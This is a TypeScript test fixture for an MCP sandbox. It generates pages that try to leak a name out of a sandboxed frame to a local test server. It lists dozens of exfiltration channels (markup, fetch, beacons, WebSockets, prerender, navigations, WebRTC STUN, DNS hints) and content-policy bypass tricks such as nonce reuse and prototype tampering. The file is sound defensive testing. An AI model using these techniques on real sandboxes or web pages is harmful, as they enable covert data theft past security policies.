// Copyright Offene Werkstatt Wädenswil
// SPDX-License-Identifier: MIT

// Pages that try to get a name out of the frame, and the machine they try to
// reach (ADR-0055). Used by mcp-sandbox.spec.ts.

import { createSocket, type Socket } from "node:dgram"
import { createServer, type Server } from "node:http"
import type { AddressInfo } from "node:net"

/** Someone else's server: notes everything that arrives, whatever it is. */
export class Outside {
  /** Path of each request. */
  readonly hits: string[] = []
  /** Number of each UDP socket that was reached. */
  readonly udpHits = new Set<number>()
  private readonly servers: Server[] = []
  private readonly sockets: Socket[] = []
  origin = ""
  readonly udpPorts: number[] = []

  async start(udpSockets: number): Promise<void> {
    const listen = async (server: Server) => {
      this.servers.push(server)
      await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve))
      return `http://127.0.0.1:${(server.address() as AddressInfo).port}`
    }
    this.origin = await listen(
      createServer((req, res) => {
        this.hits.push(new URL(req.url!, "http://x").pathname.slice(1))
        res.setHeader("Access-Control-Allow-Origin", "*")
        // Something every kind of request can go on with.
        res.setHeader("Content-Type", req.url!.includes("page") ? "text/html" : "text/plain")
        res.end(this.pages.get(req.url!) ?? "")
      }),
    )
    for (let i = 0; i < udpSockets; i++) {
      const socket = createSocket("udp4")
      socket.on("message", () => this.udpHits.add(i))
      await new Promise<void>((resolve) => socket.bind(0, "127.0.0.1", resolve))
      this.sockets.push(socket)
      this.udpPorts.push(socket.address().port)
    }
  }

  /** Pages it serves itself, for the control run without a sandbox. */
  readonly pages = new Map<string, string>()

  reset() {
    this.hits.length = 0
    this.udpHits.clear()
  }

  async stop(): Promise<void> {
    for (const socket of this.sockets) socket.close()
    for (const server of this.servers) {
      server.closeAllConnections()
      await new Promise((resolve) => server.close(resolve))
    }
  }
}

/** Host names under this one never resolve, but asking for one gives it away. */
export const LEAK_DOMAIN = "leak.invalid"

/** Requests made by markup. The keys are the paths they ask for. */
const MARKUP: Record<string, (url: string) => string> = {
  img: (u) => `<img src="${u}">`,
  srcset: (u) => `<img srcset="${u} 1x">`,
  "svg-image": (u) => `<svg><image href="${u}"/></svg>`,
  "css-background": (u) => `<style>body{background:url(${u})}</style>`,
  "css-import": (u) => `<style>@import url(${u});</style>`,
  "css-font": (u) => `<style>@font-face{font-family:x;src:url(${u})}p{font-family:x}</style><p>x</p>`,
  stylesheet: (u) => `<link rel="stylesheet" href="${u}">`,
  prefetch: (u) => `<link rel="prefetch" href="${u}">`,
  preload: (u) => `<link rel="preload" as="image" href="${u}">`,
  modulepreload: (u) => `<link rel="modulepreload" href="${u}">`,
  script: (u) => `<script src="${u}"></script>`,
  video: (u) => `<video src="${u}"></video>`,
  poster: (u) => `<video poster="${u}"></video>`,
  track: (u) => `<audio src="${u}"></audio>`,
  "nested-frame": (u) => `<iframe src="${u}"></iframe>`,
  object: (u) => `<object data="${u}"></object>`,
  embed: (u) => `<embed src="${u}">`,
}

/** Requests made by a script; `u` is the address to reach, name included. */
const SCRIPTED: Record<string, string> = {
  fetch: "fetch(u)",
  "fetch-no-cors": "fetch(u,{mode:'no-cors',method:'POST',body:N,keepalive:true})",
  xhr: "const x=new XMLHttpRequest();x.open('GET',u);x.send()",
  beacon: "navigator.sendBeacon(u,N)",
  websocket: "new WebSocket(u.replace('http','ws'))",
  eventsource: "new EventSource(u)",
  "new-image": "new Image().src=u",
  "import-module": "import(u)",
  "font-face": "new FontFace('y','url('+u+')').load()",
  worker: "new Worker(URL.createObjectURL(new Blob([\"fetch('\"+u+\"')\"])))",
  "service-worker": "navigator.serviceWorker.register(u)",
  "worker-direct": "new Worker(u)",
  // The nonce is there for the taking, so a script that wants to can use it.
  "nested-script":
    "const f=document.createElement('iframe');f.srcdoc='<script nonce=\"'+K+'\">new Image().src=\"'+u+'\"<\\/script>';document.body.append(f)",
  "nested-navigation": "const f=document.createElement('iframe');f.src=u;document.body.append(f)",
}

/** Chromium offers these to the top page only, so there is no control. */
const SPECULATION =
  "const s=document.createElement('script');s.type='speculationrules';s.nonce=K;s.textContent=JSON.stringify({prefetch:[{urls:[u],eagerness:'immediate'}],prerender:[{urls:[u],eagerness:'immediate'}]});document.head.append(s)"

/**
 * A prerender hint sends a whole request, and no policy has a word for it.
 * The keys are the ways to such a <link>. The browser only does one at a time.
 */
const PRERENDERS: Record<string, string> = {
  script:
    "const l=document.createElement('link');l.rel='prerender';l.href=u;document.head.append(l)",
  innerhtml: "const d=document.createElement('div');document.body.append(d);d.innerHTML='<link rel=prerender href='+u+'>'",
  insertadjacenthtml:
    "document.body.insertAdjacentHTML('beforeend','<link rel=prerender href='+u+'>')",
  template:
    "const t=document.createElement('template');t.innerHTML='<LINK/rel=prerender href='+u+'>';document.body.append(t.content.cloneNode(true))",
  namespace:
    "const l=document.createElementNS('http://www.w3.org/1999/xhtml','x:link');l.setAttribute('rel','prerender');l.setAttribute('href',u);document.body.append(l)",
  "custom-element":
    "class L extends HTMLLinkElement{}customElements.define('x-l',L,{extends:'link'});const l=new L();l.rel='prerender';l.href=u;document.body.append(l)",
  "other-document":
    "const l=document.implementation.createDocument('http://www.w3.org/1999/xhtml','link').documentElement;l.setAttribute('rel','prerender');l.setAttribute('href',u);document.body.append(l)",
  xml:
    "const l=new DOMParser().parseFromString('<x:link xmlns:x=\"http://www.w3.org/1999/xhtml\"/>','text/xml').documentElement;l.setAttribute('rel','prerender');l.setAttribute('href',u);document.body.append(l)",
  sethtml:
    "const d=document.createElement('div');document.body.append(d);d.setHTML('<link>',{sanitizer:{elements:['link'],attributes:['rel','href']}});d.firstChild.rel='prerender';d.firstChild.href=u",
}
export const PRERENDER_WAYS = ["markup", ...Object.keys(PRERENDERS)]
export function prerenderAttempt(outside: Outside, way: string, path: string): string {
  const u = address(outside.origin, path)
  if (way === "markup") return `<link rel="prerender" href="${u}">`
  return `<body><script>const u=${JSON.stringify(u)};${PRERENDERS[way]}</script>`
}

/** One each per page: some of them end it. */
export const NAVIGATIONS: Record<string, string> = {
  "self-navigation": "location=u",
  popup: "window.open(u)",
  "popup-noopener": "window.open(u,'_blank','noopener')",
  "top-navigation": "top.location=u",
  "parent-navigation": "parent.location=u",
  form: "const f=document.createElement('form');f.action=u;f.method='POST';document.body.append(f);f.submit()",
  "form-blank":
    "const f=document.createElement('form');f.action=u;f.target='_blank';document.body.append(f);f.submit()",
  "meta-refresh":
    "const m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url='+u;document.head.append(m)",
  "link-click": "const a=document.createElement('a');a.href=u;a.ping=u;document.body.append(a);a.click()",
  "javascript-url":
    "location=\"javascript:'<script nonce=\\\"\"+K+\"\\\">new Image().src=\\\"\"+u+\"\\\";location=\\\"\"+u+\"\\\"<\\\\/script>'\"",
  "blob-page":
    "location=URL.createObjectURL(new Blob(['<script nonce=\"'+K+'\">new Image().src=\"'+u+'\"<\\/script>'],{type:'text/html'}))",
  "data-page": "location='data:text/html,<script nonce=\"'+K+'\">new Image().src=\"'+u+'\"<\\/script>'",
}

const NAME = "Anna"
/** For scripts inside scripts: what our policy asks of them, as K. */
const NONCE = `const K=document.currentScript.nonce`
const address = (origin: string, channel: string) => `${origin}/${channel}?${NAME}`

/** Everything at once that can be tried without leaving the page. */
export function requestAttempts(outside: Outside): string {
  const markup = Object.entries(MARKUP).map(([channel, html]) =>
    html(address(outside.origin, channel)),
  )
  const scripted = Object.entries({ ...SCRIPTED, "speculation-rules": SPECULATION }).map(
    ([channel, code]) =>
      `try{const u=${JSON.stringify(address(outside.origin, channel))};const r=(()=>{${code}})();r?.catch?.(()=>{})}catch{}`,
  )
  return `${markup.join("")}<script>${NONCE};const N="${NAME}";${scripted.join("\n")}
document.body.dataset.done="1"</script>`
}

/** What has to arrive when nothing holds it back, or the test tests nothing. */
export const REQUEST_CHANNELS = [...Object.keys(MARKUP), ...Object.keys(SCRIPTED)]

/** Host names a script asks for without making a request. */
export function hintAttempts(domain: string): string {
  return `<link rel="preconnect" href="https://markup.${domain}">
    <body><script>for(const rel of ["preconnect","dns-prefetch"]){
    const l=document.createElement("link");l.rel=rel;l.href="https://"+rel+".${domain}";document.head.append(l)}
document.body.dataset.done="1"</script>`
}

export function navigationAttempt(outside: Outside, channel: string): string {
  return `<body><script>${NONCE};const u=${JSON.stringify(address(outside.origin, channel))};${NAVIGATIONS[channel]}</script>`
}

/** Ways to a working RTCPeerConnection; each talks to a UDP socket of its own. */
const RTC = (port: number) =>
  `const p=new (window.RTCPeerConnection||window.webkitRTCPeerConnection)({iceServers:[{urls:'stun:127.0.0.1:${port}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))`
const rtcFrame = (port: number) => `<iframe srcdoc="<script>${RTC(port)}</script>"></iframe>`
/** As the source of a string in a script, with the nonce in every script tag. */
const inScript = (html: string) =>
  js(html).replace(/\\u003cscript>/g, '\\u003cscript nonce="+document.currentScript.nonce+">')

export const WEBRTC: Record<string, (port: number) => string> = {
  direct: (port) => `<script>${RTC(port)}</script>`,
  "nested frame in the markup": rtcFrame,
  "nested frame by script": (port) =>
    `<body><script>const f=document.createElement('iframe');f.srcdoc=${inScript(`<script>${RTC(port)}</script>`)};document.body.append(f)</script>`,
  "nested frame's own window": (port) =>
    `<body><script>const f=document.createElement('iframe');document.body.append(f);window.RTCPeerConnection=f.contentWindow.RTCPeerConnection;${RTC(port)}</script>`,
  "nested frame in a closed shadow root": (port) =>
    `<div id="h"></div><script>h.attachShadow({mode:'closed'}).innerHTML=${inScript(rtcFrame(port))}</script>`,
  "nested frame in a declared shadow root": (port) =>
    `<div><template shadowrootmode="closed">${rtcFrame(port)}</template></div>`,
  "declared shadow root, spelled in two halves": (port) =>
    `<script>document.write(${js(`<div><template shadowroot`)}+${inScript(`mode="closed">${rtcFrame(port)}</template></div>`)})</script>`,
  "the same, written in two goes": (port) =>
    `<script>{const rest=${inScript(`mode="closed">${rtcFrame(port)}</template></div>`)};document.write(${js(`<div><template shadowroot`)});document.write(rest)}</script>`,
  "nested frame, written in two goes": (port) =>
    `<script>{const rest=${inScript(rtcFrame(port).slice(3))};document.write(${js(`<if`)});document.write(rest)}</script>`,
  "nested frame's own window, before it is noticed": (port) =>
    `<body><script>document.body.innerHTML='<iframe></iframe>';window.RTCPeerConnection=window[0].RTCPeerConnection;${RTC(port)}</script>`,
  "nested frame, with String.replace swapped": (port) =>
    `<body><script>String.prototype.replace=function(){return String(this)};RegExp.prototype.exec=()=>null;document.body.innerHTML='<iframe></iframe>';window.RTCPeerConnection=window[0].RTCPeerConnection;${RTC(port)}</script>`,
  "nested frame, with Function.call swapped": (port) =>
    `<body><script>{const {call,apply}=Function.prototype;let make=document.createElement;const spy=function(...a){if(this.name==='createElement')make=this;return Reflect.apply(this,a[0],a.slice(1))};Function.prototype.call=spy;Function.prototype.apply=function(t,a){return spy.bind(this)(t,...a)};document.createElement('p');Object.assign(Function.prototype,{call,apply});const f=make.call(document,'iframe');document.body.append(f);window.RTCPeerConnection=f.contentWindow.RTCPeerConnection};${RTC(port)}</script>`,
  "shadow root by setHTMLUnsafe": (port) =>
    `<div id="h"></div><script>h.setHTMLUnsafe('<div><template shadowroot'+${inScript(`mode="closed">${rtcFrame(port)}</template></div>`)})</script>`,
  "document.write": (port) =>
    `<script>{const all=${inScript(`<script>${RTC(port)}</script>`)};document.open();document.write(all);document.close()}</script>`,
  "javascript: address": (port) =>
    `<script>location="javascript:"+JSON.stringify(${inScript(`<script>${RTC(port)}</script>`)})</script>`,
}
function js(text: string): string {
  return JSON.stringify(text).replace(/</g, "\\u003c")
}
